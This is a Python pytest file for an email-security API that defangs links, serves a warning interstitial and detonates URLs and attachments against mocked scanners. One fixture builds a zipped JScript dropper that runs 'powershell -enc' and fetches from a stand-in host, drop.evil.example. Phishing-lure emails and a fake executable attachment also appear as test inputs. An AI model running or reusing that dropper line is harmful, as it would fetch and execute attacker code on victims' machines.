"""Link defang + interstitial, and URL/attachment detonation, end to end through the API.

Providers are faked with respx; the static worker runs for real (it's local and isolated)."""

from __future__ import annotations

import io
import zipfile
from datetime import datetime, timedelta, timezone
from email.message import EmailMessage

import httpx
import pytest
import respx
from fastapi.testclient import TestClient

from app.audit.report_builder import build_json_report as build_audit_json  # noqa: F401 (import check)
from app.core.config import settings
from app.core.defang import contains_live_url
from app.db.models import Case, DetonationResult, LinkToken
from app.detonation.targets import vt_url_id
from app.indicators import detonation as det
from app.main import app
from app.remediation_d7.service import rule_score_of
from app.scoring.risk_engine import verdict_for_score

URLSCAN = "https://urlscan.io/api/v1"
VT = "https://www.virustotal.com/api/v3"
PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 64
SCAN_ID = "11111111-2222-3333-4444-555555555555"


# ---- helpers ------------------------------------------------------------------------------------


def _live_strings(value, key=None, path="$"):
    """Every string in a JSON value that still holds a live URL (outside Cordon's own *_url keys)."""
    out = []
    if isinstance(value, str):
        if not (key and key.endswith("_url")) and contains_live_url(value):
            out.append((path, value))
    elif isinstance(value, dict):
        for k, v in value.items():
            out += _live_strings(v, k, f"{path}.{k}")
    elif isinstance(value, list):
        for i, v in enumerate(value):
            out += _live_strings(v, key, f"{path}[{i}]")
    return out


def _suspicious_eml(load_eml, link="http://portal-verify.example/verify") -> bytes:
    raw = load_eml("ai_style_phishing_request.eml").decode("utf-8")
    return raw.replace("http://company-portal-service.com/verify", link).encode("utf-8")


def _analyze(client, raw: bytes, name="x.eml") -> dict:
    resp = client.post("/api/analyze", files={"file": (name, raw, "message/rfc822")})
    assert resp.status_code == 200, resp.text
    return resp.json()


def _enable_urlscan(monkeypatch):
    monkeypatch.setattr(settings, "enable_urlscan", True)
    monkeypatch.setattr(settings, "urlscan_api_key", "test-urlscan-key")


def _enable_vt(monkeypatch):
    monkeypatch.setattr(settings, "enable_virustotal", True)
    monkeypatch.setattr(settings, "virustotal_api_key", "test-vt-key")


def _mock_urlscan(router, *, malicious=True):
    submit = router.post(f"{URLSCAN}/scan/").mock(return_value=httpx.Response(200, json={"uuid": SCAN_ID}))
    result = router.get(f"{URLSCAN}/result/{SCAN_ID}/").mock(side_effect=[
        httpx.Response(404, json={"message": "not yet"}),
        httpx.Response(200, json={"verdicts": {"overall": {
            "malicious": malicious, "score": 100 if malicious else 0,
            "categories": ["phishing"] if malicious else [], "brands": [{"name": "Microsoft"}] if malicious else []}}}),
    ])
    shot = router.get(f"https://urlscan.io/screenshots/{SCAN_ID}.png").mock(
        return_value=httpx.Response(200, content=PNG))
    return submit, result, shot


def _case(db_session, case_id) -> Case:
    import uuid

    db_session.expire_all()
    return db_session.get(Case, uuid.UUID(str(case_id)))


# ---- links never live ---------------------------------------------------------------------------


def test_no_cordon_surface_emits_a_live_link(authed_client, load_eml, db_session):
    raw = load_eml("phishing_shortener_credential_harvest.eml")
    analyzed = _analyze(authed_client, raw)
    case_id = analyzed["id"]
    # The stored row stays raw (detonation and campaign indicators need the real URL)...
    stored = _case(db_session, case_id)
    assert stored.artifacts["link_hrefs"] == ["http://bit.ly/3xAmpLe"]
    assert any("http://bit.ly" in line for i in stored.indicators for line in i["evidence"])

    # ...but nothing Cordon renders carries it live.
    key = authed_client.post("/v1/keys", json={"name": "addon"}).json()["key"]
    v1 = TestClient(app, headers={"Authorization": f"Bearer {key}"}).post(
        "/v1/analyze/email", json={"raw_email": raw.decode("utf-8")}).json()
    surfaces = {
        "analyze": analyzed,
        "case": authed_client.get(f"/api/cases/{case_id}").json(),
        "cases": authed_client.get("/api/cases").json(),
        "investigation": authed_client.get(f"/api/cases/{case_id}/investigation").json(),
        "detonation": authed_client.get(f"/api/cases/{case_id}/detonation").json(),
        "v1": v1,
    }
    for name, body in surfaces.items():
        assert _live_strings(body) == [], name
    assert "hxxp://bit[.]ly/3xAmpLe" in str(surfaces["case"]["indicators"])
    link = surfaces["detonation"]["links"][0]
    assert link["defanged"] == "hxxp://bit[.]ly/3xAmpLe"
    assert link["interstitial_url"].startswith(f"{settings.public_api_base_url}/r/")
    assert v1["links"] == [{"defanged": "hxxp://bit[.]ly/3xAmpLe", "domain": "bit[.]ly",
                            "interstitial_url": link["interstitial_url"]}]


def test_pdf_and_json_reports_defang_text():
    from app.reports.report_builder import xml_escape as report_escape
    from app.audit.report_builder import xml_escape as audit_escape

    for esc in (report_escape, audit_escape):
        assert esc("see https://evil.example/a<b") == "see hxxps://evil[.]example/a&lt;b"


def test_d7_machine_router_is_not_defanged():
    """Signed directives and search predicates must reach the add-on byte-for-byte, so the D7
    machine router opts out of the app-wide defanged responses. Checks both the setting and that
    FastAPI honors a router-level class over the app default."""
    from fastapi import APIRouter, FastAPI
    from fastapi.responses import JSONResponse

    from app.api.routes.mailbox_remediation import v1_router
    from app.core.defang import DefangedJSONResponse

    assert v1_router.default_response_class is JSONResponse
    probe = FastAPI(default_response_class=DefangedJSONResponse)
    raw = APIRouter(default_response_class=JSONResponse)
    raw.add_api_route("/raw", lambda: {"q": "http://evil.example/x"})
    probe.include_router(raw)
    probe.add_api_route("/defanged", lambda: {"q": "http://evil.example/x"})
    c = TestClient(probe)
    assert c.get("/raw").json() == {"q": "http://evil.example/x"}
    assert c.get("/defanged").json() == {"q": "hxxp://evil[.]example/x"}


# ---- interstitial ------------------------------------------------------------------------------


def _token_for(authed_client, load_eml):
    case_id = _analyze(authed_client, load_eml("phishing_shortener_credential_harvest.eml"))["id"]
    view = authed_client.get(f"/api/cases/{case_id}/detonation").json()
    return view["links"][0]["interstitial_url"].rsplit("/", 1)[1]


def test_interstitial_get_warns_and_never_redirects(authed_client, load_eml):
    token = _token_for(authed_client, load_eml)
    anon = TestClient(app, follow_redirects=False)
    resp = anon.get(f"/r/{token}")
    assert resp.status_code == 200
    assert "location" not in resp.headers
    html = resp.text
    assert "hxxp://bit[.]ly/3xAmpLe" in html
    assert "http://bit.ly" not in html
    assert "<script" not in html.lower() and "http-equiv" not in html.lower() and "<a " not in html.lower()
    assert f'<form method="post" action="/r/{token}/continue">' in html
    assert "malicious" in html  # Cordon's verdict for the email it came from
    assert resp.headers["referrer-policy"] == "no-referrer"
    assert "noindex" in resp.headers["x-robots-tag"]
    assert "script-src" not in resp.headers["content-security-policy"]


def test_interstitial_requires_the_explicit_post(authed_client, load_eml):
    token = _token_for(authed_client, load_eml)
    anon = TestClient(app, follow_redirects=False)
    assert anon.get(f"/r/{token}/continue").status_code == 405
    resp = anon.post(f"/r/{token}/continue")
    assert resp.status_code == 303
    assert resp.headers["location"] == "http://bit.ly/3xAmpLe"


def test_unknown_or_expired_token_is_404(authed_client, load_eml, db_session):
    anon = TestClient(app, follow_redirects=False)
    assert anon.get("/r/nope").status_code == 404
    assert anon.post("/r/nope/continue").status_code == 404
    token = _token_for(authed_client, load_eml)
    row = db_session.query(LinkToken).filter(LinkToken.token == token).one()
    row.expires_at = datetime.now(timezone.utc) - timedelta(days=1)
    db_session.commit()
    assert anon.get(f"/r/{token}").status_code == 404
    assert anon.post(f"/r/{token}/continue").status_code == 404


def test_non_http_links_get_no_token(db_session, test_account):
    from app.links.tokens import mint

    assert mint(db_session, test_account.account.id, "javascript:alert(1)") is None
    assert mint(db_session, test_account.account.id, "data:text/html,x") is None


# ---- URL detonation folds into the score ----------------------------------------------------------


def test_urlscan_malicious_verdict_raises_the_case(authed_client, load_eml, db_session, monkeypatch):
    _enable_urlscan(monkeypatch)
    with respx.mock(assert_all_called=True) as router:
        submit, result, shot = _mock_urlscan(router)
        body = _analyze(authed_client, _suspicious_eml(load_eml))
    assert submit.call_count == 1 and result.call_count == 2 and shot.call_count == 1
    case = _case(db_session, body["id"])
    base = case.score - case.detonation_points
    assert verdict_for_score(base).value == "suspicious"  # what the rules alone said
    assert case.detonation_points == 30 and case.score == base + 30
    assert case.verdict == "malicious"
    assert rule_score_of(case) == base  # D7 never counts it
    # Tests run the job inline right after commit, so the response already shows the rescored case.
    assert (body["score"], body["verdict"]) == (case.score, case.verdict)
    ids = [i["id"] for i in case.indicators]
    assert det.URL_MALICIOUS in ids
    assert any(r["indicator_id"] == det.URL_MALICIOUS for r in case.framework_mappings["mitre_attack"])

    view = authed_client.get(f"/api/cases/{body['id']}/detonation").json()
    res = view["links"][0]["results"][0]
    assert res["provider"] == "urlscan" and res["verdict"] == "malicious"
    assert "impersonates Microsoft" in res["categories"]
    assert res["report_url"] == f"https://urlscan.io/result/{SCAN_ID}/"
    png = authed_client.get(res["screenshot_url"])
    assert png.status_code == 200 and png.content == PNG and png.headers["content-type"] == "image/png"
    detail = authed_client.get(f"/api/cases/{body['id']}").json()
    assert detail["detonation_points"] == 30 and detail["verdict"] == "malicious"


def test_clean_scan_never_lowers_or_adds(authed_client, load_eml, db_session, monkeypatch):
    _enable_urlscan(monkeypatch)
    with respx.mock(assert_all_called=False) as router:
        _mock_urlscan(router, malicious=False)
        body = _analyze(authed_client, _suspicious_eml(load_eml))
    case = _case(db_session, body["id"])
    assert (case.score, case.verdict, case.detonation_points) == (body["score"], body["verdict"], 0)


def test_vt_hash_hit_adds_known_malicious_attachment(authed_client, db_session, monkeypatch):
    _enable_vt(monkeypatch)
    payload = b"MZ" + b"\x90" * 200
    import hashlib

    sha = hashlib.sha256(payload).hexdigest()
    m = EmailMessage()
    m["From"] = "billing@invoices-portal.example"
    m["To"] = "you@acme.com"
    m["Subject"] = "Urgent: overdue invoice, payment required today"
    m.set_content("Your account will be suspended. Open the attached invoice immediately and verify your password.")
    m.add_attachment(payload, maintype="application", subtype="octet-stream", filename="invoice.pdf.exe")
    with respx.mock(assert_all_called=False) as router:
        router.get(f"{VT}/files/{sha}").mock(return_value=httpx.Response(200, json={"data": {"attributes": {
            "last_analysis_stats": {"malicious": 5, "suspicious": 0, "harmless": 0, "undetected": 60},
            "popular_threat_classification": {"suggested_threat_label": "trojan.agenttesla"}}}}))
        behaviour = router.get(f"{VT}/files/{sha}/behaviour_summary").mock(return_value=httpx.Response(200, json={
            "data": {"processes_created": ["C:\\Users\\x\\invoice.exe"], "dns_lookups": [{"hostname": "c2.evil.example"}]}}))
        body = _analyze(authed_client, bytes(m))
    assert body["verdict"] in {"suspicious", "malicious"}
    assert behaviour.call_count == 1
    case = _case(db_session, body["id"])
    assert det.ATTACHMENT_KNOWN_MALICIOUS in [i["id"] for i in case.indicators]
    view = authed_client.get(f"/api/cases/{body['id']}/detonation").json()
    [att] = view["attachments"]
    vt = next(r for r in att["results"] if r["provider"] == "virustotal")
    # Bare domains (no scheme, no path) aren't links and are left as-is; URLs are always defanged.
    assert vt["detections"] == 5 and "Looks up: c2.evil.example" in vt["behavior"]


def test_vt_unknown_url_is_not_submitted_unless_allowed(authed_client, load_eml, db_session, monkeypatch):
    _enable_vt(monkeypatch)
    url = "http://portal-verify.example/verify"
    with respx.mock(assert_all_called=True) as router:
        router.get(f"{VT}/urls/{vt_url_id(url)}").mock(return_value=httpx.Response(404))
        body = _analyze(authed_client, _suspicious_eml(load_eml))
    row = db_session.query(DetonationResult).filter_by(provider="virustotal", kind="url").one()
    assert (row.status, row.verdict) == ("complete", "unknown")
    assert _case(db_session, body["id"]).detonation_points == 0


def test_static_sandbox_end_to_end(authed_client, db_session, monkeypatch):
    monkeypatch.setattr(settings, "enable_static_attachment_sandbox", True)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("invoice.js", "var s=new ActiveXObject('WScript.Shell'); s.Run('powershell -enc AAA'); "
                                 "var x=new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET','http://drop.evil.example/p');")
    m = EmailMessage()
    m["From"] = "billing@invoices-portal.example"
    m["To"] = "you@acme.com"
    m["Subject"] = "Urgent: overdue invoice, payment required today"
    m.set_content("Your account will be suspended. Open the attached invoice immediately and verify your password.")
    m.add_attachment(buf.getvalue(), maintype="application", subtype="zip", filename="invoice.zip")
    with respx.mock(assert_all_mocked=True):  # the static worker makes no HTTP call
        body = _analyze(authed_client, bytes(m))
    assert body["verdict"] in {"suspicious", "malicious"}
    case = _case(db_session, body["id"])
    assert det.ATTACHMENT_STATIC_MALICIOUS in [i["id"] for i in case.indicators]
    view = authed_client.get(f"/api/cases/{body['id']}/detonation").json()
    static = view["attachments"][0]["results"][0]
    assert static["provider"] == "static" and static["verdict"] == "malicious"
    assert "network blocked" in static["reason"]
    assert _live_strings(view) == []


# ---- cache, dry run, keys, failures, quota ----------------------------------------------------------


def test_cached_result_is_reused_then_refreshed_after_ttl(authed_client, load_eml, db_session, monkeypatch):
    _enable_urlscan(monkeypatch)
    with respx.mock(assert_all_called=False) as router:
        submit, _, _ = _mock_urlscan(router)
        first = _analyze(authed_client, _suspicious_eml(load_eml))
        assert submit.call_count == 1
        # Same URL, a different email: no new submission, and the cached verdict applies at save time.
        second = _analyze(authed_client, _suspicious_eml(load_eml).replace(b"Subject:", b"Subject: Re:", 1))
        assert submit.call_count == 1
        assert second["id"] != first["id"]
    second_case = _case(db_session, second["id"])
    assert det.URL_MALICIOUS in [i["id"] for i in second_case.indicators]
    assert second_case.detonation_points > 0
    row = db_session.query(DetonationResult).filter_by(provider="urlscan").one()
    row.expires_at = datetime.now(timezone.utc) - timedelta(minutes=1)
    db_session.commit()
    with respx.mock(assert_all_called=False) as router:
        submit, _, _ = _mock_urlscan(router)
        _analyze(authed_client, _suspicious_eml(load_eml).replace(b"Subject:", b"Subject: Fwd:", 1))
        assert submit.call_count == 1


def test_dry_run_records_and_makes_no_call(authed_client, load_eml, db_session, monkeypatch):
    _enable_urlscan(monkeypatch)
    _enable_vt(monkeypatch)
    monkeypatch.setattr(settings, "detonation_dry_run", True)
    with respx.mock(assert_all_mocked=True) as router:
        body = _analyze(authed_client, _suspicious_eml(load_eml))
        assert router.calls.call_count == 0
    rows = db_session.query(DetonationResult).all()
    assert {(r.provider, r.status) for r in rows} == {("urlscan", "dry_run"), ("virustotal", "dry_run")}
    assert all(r.reason.startswith("dry run: would") for r in rows)
    assert _case(db_session, body["id"]).score == body["score"]
    assert authed_client.get(f"/api/cases/{body['id']}/detonation").json()["providers"]["urlscan"] == "dry_run"


def test_flags_on_without_keys_skip_quietly(authed_client, load_eml, db_session, monkeypatch):
    monkeypatch.setattr(settings, "enable_urlscan", True)
    monkeypatch.setattr(settings, "enable_virustotal", True)
    with respx.mock(assert_all_mocked=True) as router:
        body = _analyze(authed_client, _suspicious_eml(load_eml))
        assert router.calls.call_count == 0
    case = _case(db_session, body["id"])
    assert case.detonation_points == 0
    assert not det.DETONATION_IDS & {i["id"] for i in case.indicators}
    assert db_session.query(DetonationResult).count() == 0
    view = authed_client.get(f"/api/cases/{body['id']}/detonation").json()
    assert view["providers"] == {"urlscan": "no_key", "virustotal": "no_key", "static": "off"}


@pytest.mark.parametrize("failure", [httpx.Response(500), httpx.ConnectTimeout("slow")])
def test_scanner_failure_keeps_the_score(authed_client, load_eml, db_session, monkeypatch, failure):
    _enable_urlscan(monkeypatch)
    with respx.mock(assert_all_called=False) as router:
        route = router.post(f"{URLSCAN}/scan/")
        route.mock(side_effect=failure) if isinstance(failure, Exception) else route.mock(return_value=failure)
        body = _analyze(authed_client, _suspicious_eml(load_eml))
    row = db_session.query(DetonationResult).one()
    assert row.status == "error"
    case = _case(db_session, body["id"])
    assert (case.score, case.detonation_points) == (body["score"], 0)


def test_quota_skips_the_call(authed_client, load_eml, db_session, monkeypatch):
    _enable_urlscan(monkeypatch)
    monkeypatch.setattr(settings, "urlscan_daily_budget", 0)
    with respx.mock(assert_all_mocked=True) as router:
        _analyze(authed_client, _suspicious_eml(load_eml))
        assert router.calls.call_count == 0
    assert db_session.query(DetonationResult).one().status == "quota"


def test_safe_mail_is_never_detonated(authed_client, load_eml, db_session, monkeypatch):
    _enable_urlscan(monkeypatch)
    with respx.mock(assert_all_mocked=True) as router:
        _analyze(authed_client, load_eml("benign_newsletter.eml"))
        assert router.calls.call_count == 0


def test_stale_pending_scan_resumes_by_polling(authed_client, load_eml, db_session, monkeypatch):
    _enable_urlscan(monkeypatch)
    monkeypatch.setattr(settings, "detonation_poll_seconds", 0)  # the first job gives up polling at once
    with respx.mock(assert_all_called=False) as router:
        router.post(f"{URLSCAN}/scan/").mock(return_value=httpx.Response(200, json={"uuid": SCAN_ID}))
        body = _analyze(authed_client, _suspicious_eml(load_eml))
    row = db_session.query(DetonationResult).one()
    assert row.status == "pending" and row.provider_ref == SCAN_ID
    row.submitted_at = datetime.now(timezone.utc) - timedelta(minutes=5)
    db_session.commit()
    monkeypatch.setattr(settings, "detonation_poll_seconds", 90)
    with respx.mock(assert_all_called=False) as router:
        submit, result, _ = _mock_urlscan(router)
        authed_client.get(f"/api/cases/{body['id']}/detonation")
        assert submit.call_count == 0 and result.call_count == 2  # polled the existing scan, no resubmit
    assert _case(db_session, body["id"]).verdict == "malicious"


def test_other_accounts_cannot_see_results(authed_client, other_account_authed_client, load_eml, monkeypatch, db_session):
    _enable_urlscan(monkeypatch)
    with respx.mock(assert_all_called=False) as router:
        _mock_urlscan(router)
        body = _analyze(authed_client, _suspicious_eml(load_eml))
    row = db_session.query(DetonationResult).one()
    assert other_account_authed_client.get(f"/api/cases/{body['id']}/detonation").status_code == 404
    assert other_account_authed_client.get(f"/api/detonation/{row.id}/screenshot").status_code == 404
